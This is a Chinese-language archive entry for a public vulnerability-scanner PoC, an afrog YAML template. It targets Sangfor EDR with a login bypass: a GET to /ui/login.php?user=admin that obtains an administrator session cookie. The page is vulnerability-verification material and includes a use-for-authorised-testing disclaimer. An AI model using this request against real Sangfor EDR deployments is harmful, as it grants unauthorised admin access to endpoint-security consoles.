---
title: 'sangfor-edr-arbitrary-admin-login: sangfor-edr-arbitrary-admin-login'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: sangfor-edr
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-edr-arbitrary-admin-login.yaml
biupoc_url: https://poc.biu.life/ti/Q8riF1_s83JQesZsfRviFff-K3evGkB073Xy2iOsI6WXWQvHUuNKzA1FyWFOQZRd4cVyFNNOsH1l1xvOIGQ
references:
- https://cve.imfht.com/poc_detail/759c33b897def20c82a218b2639c8db62735a975?lang=en
- https://github.com/chaitin/xray/issues/1493
- https://www.ddosi.org/afrog/
- https://blog.csdn.net/weixin_42539414/article/details/160399200
- https://www.cnblogs.com/Yang34/p/13601652.html
- https://potato.gold/article/53.html
- http://www.ol4three.com/2020/09/13/WEB/Exploit/%E6%B7%B1%E4%BF%A1%E6%9C%8D/%E6%B7%B1%E4%BF%A1%E6%9C%8D-SANGFOR%E7%BB%88%E7%AB%AF%E6%A3%80%E6%B5%8B%E5%93%8D%E5%BA%94%E5%B9%B3%E5%8F%B0-%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95/
- https://juejin.cn/post/6960675174995738655
- https://blog.csdn.net/weixin_43526443/article/details/108126978
- https://www.cnblogs.com/PANDA-Mosen/p/13547745.html
---

# sangfor-edr-arbitrary-admin-login: sangfor-edr-arbitrary-admin-login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Q8riF1_s83JQesZsfRviFff-K3evGkB073Xy2iOsI6WXWQvHUuNKzA1FyWFOQZRd4cVyFNNOsH1l1xvOIGQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：sangfor-edr
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

终端检测响应平台EDR

## PoC

```yaml
id: sangfor-edr-arbitrary-admin-login

info:
    name: sangfor-edr-arbitrary-admin-login
    author: hilson
    severity: high
    description: 终端检测响应平台EDR
    reference:
        - https://mp.weixin.qq.com/s/6aUrXcnab_EScoc0-6OKfA

rules:
    r0:
        request:
            method: GET
            path: /ui/login.php?user=admin
            follow_redirects: false
        expression: response.status == 302 && response.body.bcontains(b"/download/edr_installer_") && response.headers["set-cookie"] != ""
expression: r0()
```

独立文件：[`pocs/2025/2025_sangfor-edr-arbitrary-admin-login-sangfor-edr-arbitrary-admin-login.yaml`](../../pocs/2025/2025_sangfor-edr-arbitrary-admin-login-sangfor-edr-arbitrary-admin-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-edr-arbitrary-admin-login.yaml
- https://cve.imfht.com/poc_detail/759c33b897def20c82a218b2639c8db62735a975?lang=en
- https://github.com/chaitin/xray/issues/1493
- https://www.ddosi.org/afrog/
- https://blog.csdn.net/weixin_42539414/article/details/160399200
- https://www.cnblogs.com/Yang34/p/13601652.html
- https://potato.gold/article/53.html
- http://www.ol4three.com/2020/09/13/WEB/Exploit/%E6%B7%B1%E4%BF%A1%E6%9C%8D/%E6%B7%B1%E4%BF%A1%E6%9C%8D-SANGFOR%E7%BB%88%E7%AB%AF%E6%A3%80%E6%B5%8B%E5%93%8D%E5%BA%94%E5%B9%B3%E5%8F%B0-%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95/
- https://juejin.cn/post/6960675174995738655
- https://blog.csdn.net/weixin_43526443/article/details/108126978
- https://www.cnblogs.com/PANDA-Mosen/p/13547745.html
